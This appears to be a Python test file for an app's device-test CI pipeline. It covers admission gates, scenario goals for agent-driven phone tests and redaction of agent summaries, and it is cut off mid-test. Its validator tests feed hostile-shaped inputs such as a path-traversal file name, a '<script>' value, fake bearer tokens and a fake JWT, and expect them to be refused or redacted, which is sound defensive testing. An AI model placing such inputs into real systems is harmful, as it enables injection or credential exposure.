"""May Playground device tests (device-tests.yml): gate.py --action device-tests, prepare.py on main's head,
device_tests.py and publish.py device-open / device-push. Everything Android, GitHub and staging is faked."""

import ast
import http.client
import inspect
import datetime
import io
import json
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import tarfile
import tempfile
import time
import unittest
from unittest.mock import patch
import urllib.error

import device_agent
import device_ios
import device_mcp
import device_tests
from device_tests import DeviceTestsError
import gate
from gate import GateDenial, validate_run
import prepare
from prepare import PrepareError, fetch
import publish
from publish import PublishError
import static_check
import store
from test_renders import png

REPO, MAIN, DISPATCH = "May-Assistant/may-releases", "refs/heads/main", "workflow_dispatch"
SHA = "a" * 40
RUN = "20261021-" + SHA[:12]
ROOT = Path(__file__).resolve().parents[2]
WORKFLOW = ".github/workflows/device-tests.yml"
RECIPIENT = "age1" + "q" * 58
TOKEN = "session-token-" + "x" * 30


def no_network(opener, request, *args, **kwargs):
    url = getattr(request, "full_url", str(request))
    raise AssertionError("a device test reached the network: " + url.split("?")[0])


def network_tripwire():
    """For each device test module's setUpModule: every real urlopen (OpenerDirector.open, which the readers' bound
    defaults reach too) fails the test, so a reader a test forgot to fake never calls staging."""
    return patch("urllib.request.OpenerDirector.open", no_network)


TRIPWIRE = network_tripwire()


def setUpModule():
    TRIPWIRE.start()


def tearDownModule():
    TRIPWIRE.stop()


# Marks a line the fake adb shell read on stdin, in a run's recorded calls: never an argument.
STDIN = "<adb shell stdin>"
# A flow written for both devices, as may-app tags it.
FLOW = "appId: x\nname: A flow\ntags:\n  - android\n  - ios\n---\n- launchApp\n"
MP4 = b"\0\0\0\x18ftypmp42" + b"\0" * 32


class Done:
    def __init__(self, returncode):
        self.returncode = returncode


class GateTests(unittest.TestCase):
    def test_dispatch_and_the_nightly_schedule_from_main_alone(self):
        self.assertEqual(validate_run(REPO, MAIN, DISPATCH, SHA, "device-tests"), "may-device-tests")
        self.assertEqual(validate_run(REPO, MAIN, "schedule", "main", "device-tests"), "may-device-tests")
        self.assertIn("device-tests", gate.NO_REVIEWER_ACTIONS)
        for repo, ref, event, sha, action in ((REPO, "refs/heads/x", "schedule", "main", "device-tests"),
                                              (REPO, MAIN, "push", SHA, "device-tests"),
                                              (REPO, MAIN, "schedule", SHA, "compile"),
                                              (REPO, MAIN, DISPATCH, "main", "compile"),
                                              (REPO, MAIN, DISPATCH, "HEAD", "device-tests")):
            with self.subTest(event=event, sha=sha, action=action), self.assertRaises(GateDenial):
                validate_run(repo, ref, event, sha, action)


    def test_admission_reads_may_device_tests_alone_never_may_native_compile(self):
        # Run 39668495406: admission also checked may-native-compile, whose required reviewer (Samuel) the
        # no-reviewer rule refuses, so a dispatch could never be admitted.
        from test_compile_pr import ENVIRONMENT, POLICIES, REVIEWER_RULE
        checked = []

        def fake_json(path, token):
            name = path.split("/")[1]
            checked.append(name)
            if path.endswith("per_page=100"):
                return POLICIES
            return dict(ENVIRONMENT, protection_rules=[REVIEWER_RULE] if name == "may-native-compile" else [])

        with tempfile.TemporaryDirectory() as directory:
            output = Path(directory) / "output"
            env = {"GITHUB_REPOSITORY": REPO, "GITHUB_REF": MAIN, "GITHUB_EVENT_NAME": DISPATCH, "GH_TOKEN": "fixture",
                   "GITHUB_OUTPUT": str(output), "GITHUB_TRIGGERING_ACTOR": "samuelalake"}
            with patch.dict(os.environ, env, clear=True), patch("gate.get_json", side_effect=fake_json), \
                    patch("sys.argv", ["gate.py", "--action", "device-tests", "--source-sha", "main"]), \
                    patch("sys.stdout", new_callable=io.StringIO) as out:
                try:
                    gate.main()
                except GateDenial as denial:
                    self.fail("device-tests admission was denied: " + denial.args[0])
            self.assertEqual(sorted(set(checked)), ["may-device-tests"])
            self.assertEqual(output.read_text(), "environment=may-device-tests\nbuild_environment=may-device-tests\n")
        self.assertEqual(out.getvalue().strip(), "May device-tests admission passed for may-app main's head (a may-app "
                                                 "main commit; dispatched by samuelalake)")
        with patch("gate.get_json", side_effect=lambda path, token: POLICIES if path.endswith("per_page=100") else
                   dict(ENVIRONMENT, protection_rules=[REVIEWER_RULE])), \
                patch.dict(os.environ, env, clear=True), \
                patch("sys.argv", ["gate.py", "--action", "device-tests", "--source-sha", "main"]), \
                self.assertRaises(GateDenial):
            gate.main()

    def test_a_scheduled_run_never_starts_inside_the_no_device_test_window(self):
        """Coordinator, 3 Nov: run 41623657138, the schedule GitHub started at 10:58 UTC, ran inside 10:00-11:30."""
        at = lambda hour, minute: datetime.datetime(2026, 11, 3, hour, minute, tzinfo=datetime.timezone.utc)
        for hour, minute in ((10, 0), (10, 58), (11, 29)):
            with self.subTest(at=f"{hour}:{minute:02}"):
                with self.assertRaises(GateDenial) as denied:
                    gate.validate_window("device-tests", "schedule", at(hour, minute))
                self.assertIn("between 10:00 and 11:30 UTC", denied.exception.args[0])
        def admitted(action, event, when):
            try:
                gate.validate_window(action, event, when)
            except GateDenial as denial:
                self.fail(f"{action} {event} at {when:%H:%M} was denied: {denial.args[0]}")
        for hour, minute in ((9, 59), (11, 30), (3, 17), (21, 17)):
            with self.subTest(at=f"{hour}:{minute:02}"):
                admitted("device-tests", "schedule", at(hour, minute))
        admitted("device-tests", DISPATCH, at(10, 30))  # a dispatch is its dispatcher's own call
        admitted("compile", "schedule", at(10, 30))

    def test_admission_denies_a_scheduled_run_inside_the_window(self):
        from test_compile_pr import ENVIRONMENT, POLICIES
        env = {"GITHUB_REPOSITORY": REPO, "GITHUB_REF": MAIN, "GITHUB_EVENT_NAME": "schedule", "GH_TOKEN": "fixture"}
        inside = datetime.datetime(2026, 11, 3, 10, 58, tzinfo=datetime.timezone.utc)
        real = gate.validate_window
        with patch.dict(os.environ, env, clear=True), \
                patch("gate.get_json", side_effect=lambda path, token: POLICIES if path.endswith("per_page=100")
                      else dict(ENVIRONMENT, protection_rules=[])) as read, \
                patch("gate.validate_window", side_effect=lambda action, event: real(action, event, inside)), \
                patch("sys.argv", ["gate.py", "--action", "device-tests", "--source-sha", "main"]), \
                self.assertRaises(GateDenial):
            gate.main()
        read.assert_not_called()

    def test_the_nightly_schedule_is_set_well_before_the_window(self):
        """GitHub started it 5 to 8 hours late; at 21:17 UTC those late starts land around 02:30-05:20 UTC."""
        text = (Path(__file__).resolve().parents[2] / ".github/workflows/device-tests.yml").read_text()
        self.assertIn('    - cron: "17 21 * * *"\n', text)


class MainHeadTests(unittest.TestCase):
    def test_main_resolves_to_main_head_and_is_checked_out_exactly(self):
        with tempfile.TemporaryDirectory() as directory:
            private = Path(directory) / "may-private"
            private.mkdir()
            calls = []
            with patch("prepare.quiet", side_effect=lambda argv, log, env: calls.append(argv)), \
                    patch("prepare.git_status", return_value=0), patch("prepare.head_of", return_value=SHA):
                resolved = fetch(Path(directory) / "may-source", "git@example.invalid:x.git", "main", "fixture key",
                                 private, "app", main_history=True)
        self.assertEqual(resolved, SHA)
        self.assertIn(["git", "-C", str(Path(directory) / "may-source"), "-c", "advice.detachedHead=false", "checkout",
                       "--quiet", "--detach", SHA], calls)

    def test_main_is_refused_outside_main_history_and_unresolved_heads(self):
        with tempfile.TemporaryDirectory() as directory:
            private = Path(directory) / "may-private"
            private.mkdir()
            with patch("prepare.quiet"), patch("prepare.git_status", return_value=0), \
                    patch("prepare.head_of", return_value=SHA), self.assertRaises(PrepareError):
                fetch(Path(directory) / "a", "git@example.invalid:x.git", "main", "k", private, "app", pull="42")
            with patch("prepare.quiet"), patch("prepare.git_status", return_value=0), \
                    patch("prepare.head_of", return_value=""), self.assertRaises(PrepareError):
                fetch(Path(directory) / "b", "git@example.invalid:x.git", "main", "k", private, "app",
                      main_history=True)


class ScenarioTests(unittest.TestCase):
    def test_the_committed_list(self):
        ids = [row["id"] for row in device_tests.scenarios()]
        # Onboarding runs last (coordinator, 26 Oct), so its account's time never crowds out chat and notes.
        self.assertEqual(ids, ["sign-in", "sign-out", "connections", "connection-detail", "chat", "notes", "poll",
                               "poll-skip", "routines", "onboarding"])
        self.assertEqual([row["id"] for row in device_tests.scenarios("all", "ios")],
                         ids[:-1] + ["chat-open-from-card", "onboarding"], "both devices run all, and iOS the card row")
        self.assertEqual([row["id"] for row in device_tests.scenarios("connections")], ["connections"])
        with self.assertRaises(DeviceTestsError):
            device_tests.scenarios("sign-in,unknown")

    def test_the_browser_row_runs_only_when_named(self):
        """Coordinator, 23 Dec: May's browser on phones with a real page (Samuel had seen only a drawn sample). Each run
        is a browser task on staging, whose $5 a day all of staging shares, so the row runs only when a dispatch names
        it, never in all or the nightly run."""
        self.assertNotIn("browser", [row["id"] for row in device_tests.scenarios()])
        self.assertNotIn("browser", [row["id"] for row in device_tests.scenarios("all", "ios")])
        # The judge and the run's report read every row a run could have, this one too (review of #235).
        for platform in ("android", "ios"):
            self.assertIn("browser", [row["id"] for row in device_tests.scenarios("all", platform, on_request=True)])
        import publish
        self.assertIn("browser", publish.scenario_titles())
        for platform in ("android", "ios"):
            row = device_tests.scenarios("browser", platform)[0]
            self.assertEqual((row["on_request"], row["chat"], row["outward"], row["truth"]),
                             (True, True, False, [{"delivery": "succeeded"}]))
            for words in ("Take control", "type Abuja", "Tap Done", "Rotate the phone to landscape",
                          "rotate it back to portrait", "a full screen view"):
                self.assertIn(words, row["goal"])
            typed = re.findall(r"(?:this message|type): (.+?\.) (?:When|Then|Instead)", row["goal"])
            self.assertEqual(len(typed), 1)
            self.assertTrue(device_tests.device_mcp.TEXT.fullmatch(typed[0].replace("{tag}", "qa-40123018291")))
            self.assertNotIn("http", row["goal"], "a public page by name: the message can't hold a slash")

    def test_chat_notes_and_sign_out_carry_server_truth(self):
        """Coordinator, 25 Oct: chat's delivery, notes' tagged task with its note, sign-out's session refused."""
        rows = {row["id"]: row for row in device_tests.scenarios()}
        self.assertEqual(rows["chat"]["truth"], [{"delivery": "succeeded"}])
        self.assertEqual(rows["notes"]["truth"], [{"get": "/v1/commitments", "task": "{tag} task",
                                                    "note": "{tag} note from the device test"}])
        self.assertIn("type: {tag} note from the device test", rows["notes"]["goal"], "the words the agent types")
        self.assertEqual(rows["sign-out"]["server"], [{"get": "/v1/me", "expect": 401}])
        chat = dict(rows["chat"], truth=[{"delivery": "succeeded"}, {"question": "answered"}])
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "s.json"
            path.write_text(json.dumps([chat]))
            with patch("device_tests.SCENARIOS", path):
                self.assertEqual(device_tests.scenarios()[0]["truth"], chat["truth"])

    def test_sign_out_passes_only_when_its_session_is_refused(self):
        row = {"driver": "maestro", "server": [{"get": "/v1/me", "expect": 401}]}
        for status, verdict in ((401, "pass"), (200, "fail"), (0, "fail")):
            with self.subTest(status=status):
                entry = {"server": [{"get": "/v1/me", "status": status, "pass": status == 401}]}
                device_tests.settle(entry, row, True)
                self.assertEqual(entry["verdict"], verdict)
        entry = {"server": [{"get": "/v1/me", "status": 401, "pass": True}]}
        device_tests.settle(entry, row, False)
        self.assertEqual(entry["verdict"], "fail", "a flow that failed is a fail whatever the server says")

    def test_the_notes_scenario_writes_into_its_own_new_task_and_ends_on_it(self):
        """Run 40063426822: "the first item you see" was the shared account's, so the note joined the previous run's.
        Coordinator, 26 Oct: run 40243708096 still tapped "file taxes", so the goal forbids opening any existing task.
        Coordinator, 28 Oct: run 40687078761 failed notes on the app that passed it on 25 Oct, because the goal deleted
        the task and the judge's screen at done showed no note; the goal ends on the task showing it."""
        goal = device_tests.scenarios("notes")[0]["goal"]
        self.assertIn("Do not open any existing task; create a new one. Add a new task titled {tag} task", goal)
        self.assertTrue(goal.endswith("open the {tag} task again and check that the note is shown on it."))
        self.assertNotIn("delete", goal.lower())
        self.assertNotIn("first item", goal)

    def test_the_notes_scenario_uses_the_details_notes_field(self):
        """Run 40095010166: the task detail has Details, Thread and Files, its notes field on Details ("Add notes");
        both judges failed a goal that asked for a Notes tab."""
        goal = device_tests.scenarios("notes")[0]["goal"]
        self.assertIn("On its Details tab, tap the notes field that says Add notes", goal)
        self.assertIn("tap the Agenda tab in the bottom bar (not a chat)", goal,
                      "run 40113277692: on iOS the agent opened the chat named May, never Agenda")
        self.assertIn("open the {tag} task again", goal, "the note is checked after reopening the task")
        for stale in ("Notes tab", "Take notes"):
            self.assertNotIn(stale, goal)

    def test_the_notes_scenario_checks_the_agenda_tab_took_before_going_on(self):
        """Runs 82 and 83 (coordinator and N, 6 Nov): on iOS the Agenda tab's tap did nothing and notes was blocked; the
        app was unchanged into run 84, which passed. The goal reads the hierarchy and taps the tab's own element again."""
        goal = device_tests.scenarios("notes")[0]["goal"]
        self.assertIn("if the Agenda screen is not showing yet, tap the Agenda tab again at the centre of its own "
                      "element in the hierarchy, and check again, up to three times, before doing anything else", goal)

    def test_onboarding_accepts_the_test_accounts_unavailable_number_screen(self):
        """Run 83 (coordinator and N, 6 Nov): a test session's number search is refused (test_session_blocked), so the
        phone step shows an unavailable screen with Continue alone, on both platforms; the judge failed the Continue."""
        goal = device_tests.scenarios("onboarding")[0]["goal"]
        self.assertIn("if the phone step instead says a number is unavailable for this account and offers only "
                      "Continue, tap Continue there", goal)
        self.assertIn("never making an address or getting a number", goal)

    def test_every_text_a_goal_asks_the_agent_to_type_is_text_type_accepts(self):
        """The security read of #110: "I'd" and "I'll" were refused by type, so the agent could never send them."""
        typed = []
        for row in device_tests.scenarios("all"):
            typed += re.findall(r"(?:this message|type): (.+?\.) (?:When|Then|Instead)", row.get("goal", ""))
        self.assertGreaterEqual(len(typed), 6)
        for text in typed:
            with self.subTest(text=text):
                self.assertTrue(device_tests.device_mcp.TEXT.fullmatch(text.replace("{tag}", "qa-40123018291")))

    def test_chat_goals_open_the_runs_own_chat_and_never_the_plus_button(self):
        """Run 40119835677: "start a new chat" sent the agent to +, which makes agents, tasks and projects. Coordinator,
        26 Oct: each run talks in a chat of its own (made before the agent starts), never the shared May chat."""
        for scenario in ("chat", "poll", "poll-skip", "routines"):
            row = device_tests.scenarios(scenario)[0]
            self.assertIs(row["chat"], True)
            self.assertIn("open the chat named {platform} chat {tag}, made for this test; do not open the chat "
                          "named May or any other chat, and do not use the + button. Chats named for the other "
                          "platform (Android or iOS) are also listed; never open them.", row["goal"])
            self.assertNotIn("start a new chat", row["goal"])
        self.assertEqual([row["id"] for row in device_tests.scenarios() if row.get("chat")],
                         ["chat", "poll", "poll-skip", "routines"])

    def test_goals_follow_their_prototypes_main_path_short_of_any_outward_step(self):
        """Coordinator, 24 Oct: where a flow has a prototype, its scenario follows the main path, so Expected and
        Recording line up on the board; a step that makes an address, rents a number or connects an app is skipped."""
        goals = {row["id"]: row["goal"] for row in device_tests.scenarios("chat,onboarding", "android")}
        # The run's own chat is an agent of its own, whose composer may not read "Ask May": the field by place.
        for step in ("Tap the message field at the bottom", "wait until May's reply is posted under your message"):
            self.assertIn(step, goals["chat"])
        for step in ("tap Accept and continue", "on I have my own computer tap Continue", "tap Purple, then Continue"):
            self.assertIn(step, goals["onboarding"])
        for never in ("never making an address or getting a number", "never connecting an app",
                      "never turning on notifications"):
            self.assertIn(never, goals["onboarding"])
        self.assertNotRegex(goals["onboarding"], r"tap (Use this address|Get this number|Allow\b|Connect\b|Turn on)")

    def test_onboarding_ends_at_not_now_on_let_me_reach_you_or_the_main_tabs(self):
        """Run 40290647340: the iOS agent reached Let me reach you and never finished, so its 20 minutes left chat,
        notes and poll-skip no budget. Coordinator, 26 Oct: Not now there, or the main tabs, is done."""
        goal = device_tests.scenarios("onboarding", "ios")[0]["goal"]
        self.assertIn("on Let me reach you tap Not now", goal)
        self.assertIn("You are done, and must stop at once and report success, as soon as you have tapped Not now on Let "
                      "me reach you, or as soon as the app's main tabs (Chats, Agenda) show", goal)
        # may-app #1430 (M, 27 Oct): with notifications already allowed (the Android emulator), Let me reach you is
        # skipped, and only Start chatting on I'm all set leaves onboarding for the main tabs.
        self.assertIn("on I'm all set, tap Start chatting", goal)

    def test_every_agent_scenario_fits_inside_one_test_session(self):
        """Run 40063426822: an iOS session ended mid-scenario; a session lasts SESSION_SECONDS and has no refresh, so
        each agent's cap leaves ten minutes for the launch, recording, stop and server reads."""
        for seconds in (device_agent.AGENT_SECONDS, device_agent.IOS_AGENT_SECONDS):
            self.assertLessEqual(seconds + 10 * 60, device_tests.SESSION_SECONDS)

    def test_the_chat_scripts_are_neutral_and_carry_the_tag(self):
        """Run 40087626039: "a question about my week" drew crisis-safety replies; the scripts test delivery, not that."""
        goals = {row["id"]: row["goal"] for row in device_tests.scenarios("chat,poll,poll-skip", "android")}
        self.assertIn("Reply with the word received", goals["chat"])
        for scenario in ("poll", "poll-skip"):
            self.assertIn("which fruit I would like as a snack, with three choices, tag {tag}", goals[scenario])
        self.assertIn("I will answer myself: apples, {tag}", goals["poll-skip"])
        for scenario, goal in goals.items():
            with self.subTest(scenario=scenario):
                self.assertNotRegex(goal.lower(), r"\b(week|feel|feeling|mood|stress|worr)", "no personal or feelings topic")

    def test_malformed_rows_are_refused(self):
        good = device_tests.scenarios()[0]
        for change in ({"id": "Sign In"}, {"flow": "../x.yaml"}, {"driver": "shell"}, {"platforms": ["web"]},
                       {"outward": "no"}, {"fresh": "yes"}, {"server": [{"get": "https://elsewhere/v1/x", "expect": 200}]},
                       {"server": [{"get": "/v1/me", "expect": 500}]}, {"server": [{"get": "/v1/me", "expect": 302}]},
                       {"server": [{"get": "/v1/me", "expect": 401.0}]}, {"server": [{"get": "/v1/me", "expect": True}]},
                       {"chat": True}):
            with self.subTest(change=change), tempfile.TemporaryDirectory() as directory:
                path = Path(directory) / "s.json"
                path.write_text(json.dumps([dict(good, **change)]))
                with patch("device_tests.SCENARIOS", path), self.assertRaises(DeviceTestsError):
                    device_tests.scenarios()
        agent = device_tests.scenarios("notes")[0]
        for change in ({"goal": "no tag here"}, {"goal": "{tag} " + "x" * 1500}, {"flow": "notes.yaml"},
                       {"truth": [{"get": "/v1/account/devices"}]}, {"truth": [{"get": "/v1/routines", "x": 1}]},
                       {"truth": [{"get": "/v1/event-notes"}]}, {"truth": [{"question": "pending"}]},
                       {"truth": [{"question": "answered", "get": "/v1/routines"}]},
                       {"truth": "/v1/routines"},
                       # The note truth: on the agenda alone, the scenario's tag first, words the goal asks for.
                       {"truth": [{"get": "/v1/routines", "note": "{tag} note from the device test"}]},
                       {"truth": [{"get": "/v1/commitments", "note": "note from the device test"}]},
                       {"truth": [{"get": "/v1/commitments", "note": "{tag} a different note"}]},
                       {"truth": [{"get": "/v1/commitments", "note": "{tag} " + "x" * 200}]},
                       {"truth": [{"get": "/v1/commitments", "note": 7}]},
                       {"truth": [{"get": "/v1/commitments", "note": "{tag} note from the device test", "x": 1}]},
                       {"truth": [{"get": "/v1/commitments", "note": "{tag} note from the device test"}]},
                       {"truth": [{"get": "/v1/commitments", "task": "{tag} other task",
                                   "note": "{tag} note from the device test"}]},
                       {"truth": [{"get": "/v1/commitments", "task": "file taxes",
                                   "note": "{tag} note from the device test"}]},
                       # The note's task is new (coordinator, 26 Oct), and the goal ends on it, never deleting it
                       # (coordinator, 28 Oct).
                       {"goal": agent["goal"].replace("Do not open any existing task; create a new one. ", "")},
                       {"goal": agent["goal"].replace(" shown on it.", " shown on it, then delete the {tag} task.")},
                       {"goal": agent["goal"].replace(" shown on it.", " shown on it, then stop.")},
                       # A chat of its own: an agent row that sends May a message and opens it by name.
                       {"chat": True}, {"chat": False}, {"chat": "yes"},
                       # Delivery truth: only for a goal that sends May a message, and only "succeeded".
                       {"truth": [{"delivery": "succeeded"}]}, {"truth": [{"delivery": "failed"}]}):
            with self.subTest(change=change), tempfile.TemporaryDirectory() as directory:
                path = Path(directory) / "s.json"
                path.write_text(json.dumps([dict(agent, **change)]))
                with patch("device_tests.SCENARIOS", path), self.assertRaises(DeviceTestsError):
                    device_tests.scenarios()
        chat = device_tests.scenarios("chat")[0]
        shared = {key: value for key, value in chat.items() if key != "chat"}
        # Independent review of #132: a row that sends May a message needs a chat of its own, never the shared one.
        # Run 41358220544: a chat row's goal also says the other platform's chats are never opened.
        for change in ({"goal": chat["goal"].replace("open the chat named {platform} chat {tag}",
                                                     "open the chat named May")},
                       {"goal": chat["goal"].replace(" " + device_tests.OTHER_CHATS, "")},
                       {"chat": False}, {"_without_chat": True}):
            with self.subTest(change=change), tempfile.TemporaryDirectory() as directory:
                path = Path(directory) / "s.json"
                path.write_text(json.dumps([shared if "_without_chat" in change else dict(chat, **change)]))
                with patch("device_tests.SCENARIOS", path), self.assertRaises(DeviceTestsError):
                    device_tests.scenarios()

    def test_onboarding_is_capped_at_600_seconds_on_both_platforms_and_other_rows_keep_the_default(self):
        rows = {row["id"]: row for row in device_tests.scenarios("chat,onboarding", "ios")}
        self.assertEqual(rows["onboarding"]["seconds"], 600)
        for default in (device_agent.AGENT_SECONDS, device_agent.IOS_AGENT_SECONDS):
            with self.subTest(default=default):
                self.assertEqual(device_tests.agent_seconds(rows["onboarding"], default), 600)
                self.assertEqual(device_tests.cap(rows["onboarding"], default), 600)
                self.assertEqual(device_tests.agent_seconds(rows["chat"], default), default)
        # A row's seconds only ever shortens the platform's own cap.
        self.assertEqual(device_tests.agent_seconds({"seconds": 900}, 600), 600)
        agent = device_tests.scenarios("notes")[0]
        for change in ({"seconds": 299}, {"seconds": device_agent.AGENT_SECONDS + 1}, {"seconds": 600.0},
                       {"seconds": "600"}, {"seconds": True}):
            with self.subTest(change=change), tempfile.TemporaryDirectory() as directory:
                path = Path(directory) / "s.json"
                path.write_text(json.dumps([dict(agent, **change)]))
                with patch("device_tests.SCENARIOS", path), self.assertRaises(DeviceTestsError):
                    device_tests.scenarios()
        maestro = device_tests.scenarios("sign-in")[0]
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "s.json"
            path.write_text(json.dumps([dict(maestro, seconds=600)]))
            with patch("device_tests.SCENARIOS", path), self.assertRaises(DeviceTestsError):
                device_tests.scenarios()

    def test_only_an_agent_row_sets_its_own_steps_above_the_default(self):
        skip = device_tests.scenarios("poll-skip")[0]
        self.assertEqual(skip.get("steps"), 120, "coordinator, 25 Oct: poll-skip types its free reply in 120 steps")
        self.assertEqual(skip["goal"].count("I will answer myself: apples, {tag}."), 1, "its messages as they were")
        for row, change in ((skip, {"steps": device_mcp.MAX_ACTIONS}), (skip, {"steps": device_mcp.MOST_ACTIONS + 1}),
                            (skip, {"steps": "120"}), (skip, {"steps": 120.0}), (skip, {"steps": True}),
                            (device_tests.scenarios("sign-in")[0], {"steps": 120})):
            row = dict(row, **change)
            with self.subTest(change=change, driver=row["driver"]), tempfile.TemporaryDirectory() as directory:
                path = Path(directory) / "s.json"
                path.write_text(json.dumps([row]))
                with patch("device_tests.SCENARIOS", path):
                    try:
                        device_tests.scenarios()
                    except DeviceTestsError:
                        continue
                self.fail(f"a row with {change} was accepted")
        self.assertEqual(device_tests.steps(skip), {"MAY_DEVICE_STEPS": "120"})
        self.assertEqual(device_tests.steps(device_tests.scenarios("poll")[0]), {"MAY_DEVICE_STEPS": "120"},
                         "run 40232904242: poll ran out at 80 steps typing its message")
        self.assertEqual(device_tests.steps(device_tests.scenarios("chat")[0]), {})

    def test_the_poll_goals_act_only_on_their_own_card_in_their_own_chat(self):
        """Run 40232904242: poll-skip met poll's unanswered card in the shared May chat and stopped. Each now runs in
        its own chat, where the only card is its own; poll-skip checks that same card is skipped."""
        for scenario in ("poll", "poll-skip"):
            with self.subTest(scenario=scenario):
                goal = device_tests.scenarios(scenario)[0]["goal"]
                self.assertIn("open the chat named {platform} chat {tag}", goal)
                self.assertNotIn("Earlier question cards", goal)
        self.assertIn("check that the same question card now shows as skipped", device_tests.scenarios("poll-skip")[0]
                      ["goal"])
        self.assertEqual(device_tests.scenarios("poll-skip")[0]["goal"].count("I will answer myself: apples, {tag}."), 1,
                         "its messages as they were")

    def test_only_a_fresh_agent_row_records_onboarding(self):
        onboarding = device_tests.scenarios("onboarding")[0]
        self.assertEqual((onboarding["driver"], onboarding["fresh"], onboarding["onboarding"]),
                         ("agent", True, device_tests.RECORD))
        for row, change in ((onboarding, {"fresh": False}), (onboarding, {"onboarding": "skip"}),
                            (onboarding, {"onboarding": True}), (dict(onboarding), {"fresh": None}),
                            (device_tests.scenarios("sign-in")[0], {"fresh": True, "onboarding": "record"})):
            row = {key: value for key, value in dict(row, **change).items() if value is not None}
            with self.subTest(change=change, driver=row["driver"]), tempfile.TemporaryDirectory() as directory:
                path = Path(directory) / "s.json"
                path.write_text(json.dumps([row]))
                with patch("device_tests.SCENARIOS", path):
                    try:
                        device_tests.scenarios()
                    except DeviceTestsError:
                        continue
                self.fail(f"a row with {change} was accepted")


class FakeReply(io.BytesIO):
    status = 200

    def __enter__(self):
        return self

    def __exit__(self, *args):
        return False


class SealedAgentTests(unittest.TestCase):
    """Coordinator, 24 Oct: the agent's outcome, steps and summary go into the private report.json alone."""

    def test_the_summary_is_redacted_capped_and_shaped(self):
        jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ0ZXN0In0.c2ln"
        summary = ("Typed the message but never found send.\nAuthorization: Bearer " + TOKEN + "\ntoken " + jwt +
                   "\nSigned in as sam.avery@example.com.\n" + "More. " * 100)
        sealed = device_tests.sealed_agent({"outcome": "blocked", "summary": summary, "actions": 80})
        self.assertEqual((sealed["outcome"], sealed["actions"]), ("blocked", 80))
        self.assertLessEqual(len(sealed["summary"]), device_tests.MAX_AGENT_SUMMARY)
        self.assertTrue(sealed["summary"].startswith("Typed the message but never found send. Signed in as "
                                                     "***@example.com."))
        for secret in (TOKEN, jwt, "Bearer", "sam.avery"):
            self.assertNotIn(secret, sealed["summary"])
        self.assertTrue(publish.agent_ok(sealed))
        odd = device_tests.sealed_agent({"outcome": "finished", "summary": 7, "actions": "80"})
        self.assertEqual(odd, {"outcome": None, "actions": 0, "summary": "7", "hierarchy_failure": None,
                               "hierarchy_cause": None, "refusal_cause": None})
        failing = device_tests.sealed_agent({"outcome": "completed", "summary": "ok", "hierarchy_failure": "no idle state"})
        self.assertEqual(failing["hierarchy_failure"], "no idle state", "why the judge had no screen, sealed")
        self.assertTrue(publish.agent_ok(failing))
        for odd_failure in ("<b>", "No Idle State", 3):
            self.assertIsNone(device_tests.sealed_agent({"hierarchy_failure": odd_failure})["hierarchy_failure"])
        # The iOS driver's cause (coordinator, 26 Oct): fixed words alone, sealed and accepted by publish.
        caused = device_tests.sealed_agent({"hierarchy_failure": "iOS hierarchy failed", "hierarchy_cause": "not idle",
                                            "refusal_cause": "lost connection"})
        self.assertEqual((caused["hierarchy_cause"], caused["refusal_cause"]), ("not idle", "lost connection"))
        self.assertTrue(publish.agent_ok(caused))
        for odd_cause in ("Connection refused 10.0.0.1", "Not Idle", 3):
            self.assertIsNone(device_tests.sealed_agent({"hierarchy_cause": odd_cause})["hierarchy_cause"])
            self.assertFalse(publish.agent_ok(dict(caused, refusal_cause=odd_cause)))
        self.assertTrue(publish.agent_ok({"outcome": None, "actions": 0, "summary": "", "hierarchy_failure": None}),
                        "a report sealed before the causes is read as null")

    def test_joining_redacted_lines_never_makes_a_secret_shaped_summary(self):
        """The security read of #110: "may_token:" and an opaque value, harmless line by line, joined into one."""
        sealed = device_tests.sealed_agent({"outcome": "blocked", "actions": 3,
                                            "summary": "Tapped send.\nmay_token:\nZm9vYmFyYmF6cXV4cXV1eHF1dXg\nNo reply."})
        self.assertTrue(publish.agent_ok(sealed), "publish never refuses a report for a summary the writer sealed")
        self.assertEqual(device_tests.kept_lines(sealed["summary"].encode(), ""), (sealed["summary"].encode(), 0))
        self.assertNotIn("Zm9vYmFy", sealed["summary"])
        spaced = device_tests.sealed_agent({"summary": "Tapped send.\nmay_token:\n\n  Zm9vYmFyYmF6cXV4cXV1eHF1dXg\nNo reply."})
        self.assertEqual(spaced["summary"], "Tapped send. No reply.", "a blank line never separates a key from its value")
        whole = device_tests.sealed_agent({"summary": "Tapped send.\nmay_token: Zm9vYmFyYmF6cXV4cXV1eHF1dXg\nNo reply."})
        self.assertEqual(whole["summary"], "Tapped send. No reply.", "a line holding its own value takes nothing more")
        kept = device_tests.sealed_agent({"summary": "Opened the May chat.\nTyped the message.\nTapped send."})
        self.assertEqual(kept["summary"], "Opened the May chat. Typed the message. Tapped send.")

    def test_a_scenario_that_sends_passes_only_when_every_reply_succeeded(self):
        """The security read of #110: the May chat shows earlier runs' replies, so the screen alone can't pass it."""
        record, judged = {"state": "ok", "outcome": "completed"}, ("pass", "")
        for codes, reason in ((["cancelled"], device_tests.DELIVERY_FAILED), (["queued"], device_tests.DELIVERY_FAILED),
                              (["running"], device_tests.DELIVERY_FAILED), (["no run"], device_tests.DELIVERY_FAILED),
                              ([device_tests.NONE_STORED], device_tests.DELIVERY_FAILED),
                              ([], device_tests.DELIVERY_FAILED),
                              (["succeeded", "failed (model_rejected_request)"], device_tests.DELIVERY_FAILED),
                              (None, device_tests.NOT_JUDGED)):
            with self.subTest(codes=codes):
                entry = {"server": []} if codes is None else {"server": [], "delivery": codes}
                self.assertEqual(device_tests.combined(entry, record, judged, sends=True),
                                 {"verdict": "fail", "reason": reason})
        self.assertEqual(device_tests.combined({"server": [], "delivery": ["succeeded", "succeeded"]}, record, judged,
                                               sends=True)["verdict"], "ui-pass")
        self.assertEqual(device_tests.combined({"server": []}, record, judged)["verdict"], "ui-pass",
                         "a scenario that sends nothing has no codes to wait for")

    def test_publish_refuses_a_sealed_account_out_of_shape(self):
        good = {"outcome": "completed", "actions": 3, "summary": "ok", "hierarchy_failure": None}
        self.assertTrue(publish.agent_ok(good))
        for bad in (dict(good, summary="x" * (device_tests.MAX_AGENT_SUMMARY + 1)),
                    dict(good, summary="Cookie: sid=1"), dict(good, summary="sam@example.com"),
                    dict(good, outcome="finished"), dict(good, actions=999), dict(good, extra=1), "ok",
                    dict(good, hierarchy_failure="<script>")):
